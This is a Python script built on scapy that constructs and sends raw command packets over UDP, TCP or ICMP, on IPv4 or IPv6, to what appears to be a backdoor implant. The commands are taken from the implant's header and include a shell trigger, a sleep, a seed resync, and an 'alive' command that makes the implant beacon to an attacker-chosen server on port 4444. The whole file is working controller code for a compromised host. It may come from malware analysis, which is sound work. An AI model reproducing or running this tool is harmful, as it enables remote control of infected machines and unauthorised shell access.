#!/usr/bin/env python3
import argparse
import socket
import struct
import sys

try:
    from scapy.all import (sendp, Ether, IP, IPv6, TCP, UDP, ICMP,
                           ICMPv6EchoRequest, Raw)
except ImportError:
    sys.exit("pip install scapy")

# COMMAND enum values (from your header)
CMD_SHELL = 0x010
CMD_CLOSE = 0x020
CMD_SLEEP = 0x030
CMD_ALIVE = 0x040
CMD_SYNCR = 0x060

CMD_MAP = {
    'shell': CMD_SHELL,
    'close': CMD_CLOSE,
    'sleep': CMD_SLEEP,
    'alive': CMD_ALIVE,
    'syncr': CMD_SYNCR,
}

ENUM_FMT = {1: '<B', 2: '<H', 4: '<I'}   # -fshort-enums일 때만 1/2

def build_payload(cmd, p1=0, p2=0, p3_port=0, p4_inaddr=b'\x00\x00\x00\x00',
                  p5=b'', enum_size=4):
    if len(p4_inaddr) != 4:
        raise ValueError("param_4 must be 4 bytes (network order in_addr_t)")
    if len(p5) > 1024:
        raise ValueError("param_5 exceeds 1024 bytes")
    p5 = p5.ljust(1024, b'\x00')
    return (
        struct.pack(ENUM_FMT[enum_size], cmd) +
        struct.pack('<i', p1) +          # param_1 signed
        struct.pack('<I', p2) +          # param_2 unsigned
        struct.pack('>H', p3_port) +     # param_3 in_port_t (net order bytes)
        p4_inaddr +                       # param_4 in_addr_t (net order bytes)
        p5
    )

def build_frame(proto, dst, payload, sport, dport):
    if proto == 'udp':    return Ether()/IP(dst=dst)/UDP(sport=sport, dport=dport)/Raw(load=payload)
    if proto == 'tcp':    return Ether()/IP(dst=dst)/TCP(sport=sport, dport=dport)/Raw(load=payload)
    if proto == 'icmp':   return Ether()/IP(dst=dst)/ICMP()/Raw(load=payload)
    if proto == 'udp6':   return Ether()/IPv6(dst=dst)/UDP(sport=sport, dport=dport)/Raw(load=payload)
    if proto == 'tcp6':   return Ether()/IPv6(dst=dst)/TCP(sport=sport, dport=dport)/Raw(load=payload)
    if proto == 'icmp6':  return Ether()/IPv6(dst=dst)/ICMPv6EchoRequest()/Raw(load=payload)
    raise ValueError(f"unknown proto: {proto}")

def main():
    ap = argparse.ArgumentParser(
        formatter_class=argparse.ArgumentDefaultsHelpFormatter)
    ap.add_argument('cmd', choices=CMD_MAP.keys(), help='command to invoke')
    ap.add_argument('--proto', choices=['udp','tcp','icmp','udp6','tcp6','icmp6'],
                    default='udp')
    ap.add_argument('--dst',   default='127.0.0.1')
    ap.add_argument('--sport', type=int, default=1234)
    ap.add_argument('--dport', type=int, default=1234)
    ap.add_argument('--iface', default='lo')

    # command-specific
    g = ap.add_argument_group('per-command options')
    g.add_argument('--duration', type=int, default=60,    help='sleep: seconds')
    g.add_argument('--seed',     type=lambda s: int(s,0), default=0,
                   help='syncr: srand seed (supports 0x..)')
    g.add_argument('--server-ip',   default='127.0.0.1', help='alive: beacon target IP')
    g.add_argument('--server-port', type=int, default=4444, help='alive: beacon target UDP port')

    ap.add_argument('--enum-size', type=int, choices=[1,2,4], default=4,
                    help='sizeof(COMMAND); default 4 (GCC default). Set to 1/2 if built with -fshort-enums')
    ap.add_argument('--dry-run', action='store_true', help='print only, do not send')

    a = ap.parse_args()
    cmd = CMD_MAP[a.cmd]

    p1, p2, p3, p4 = 0, 0, 0, b'\x00\x00\x00\x00'
    if a.cmd == 'sleep':  p1 = a.duration
    elif a.cmd == 'syncr': p2 = a.seed & 0xFFFFFFFF
    elif a.cmd == 'alive':
        p3 = a.server_port
        p4 = socket.inet_aton(a.server_ip)

    payload = build_payload(cmd, p1, p2, p3, p4, enum_size=a.enum_size)
    expected = a.enum_size + 4 + 4 + 2 + 4 + 1024
    assert len(payload) == expected, (len(payload), expected)

    print(f"[+] cmd        = {a.cmd} ({cmd:#x})")
    print(f"[+] proto/dst  = {a.proto} / {a.dst}  sport={a.sport} dport={a.dport}")
    print(f"[+] payload len= {len(payload)}  head={payload[:24].hex()}")
    if a.cmd == 'alive':
        print(f"[+] beacon     -> {a.server_ip}:{a.server_port}/udp")
    if a.cmd == 'sleep':
        print(f"[+] duration   = {a.duration}s")
    if a.cmd == 'syncr':
        print(f"[+] seed       = {a.seed:#x}")

    if a.dry_run:
        return

    pkt = build_frame(a.proto, a.dst, payload, a.sport, a.dport)
    sendp(pkt, iface=a.iface, verbose=False)
    print("[+] sent")

if __name__ == '__main__':
    main()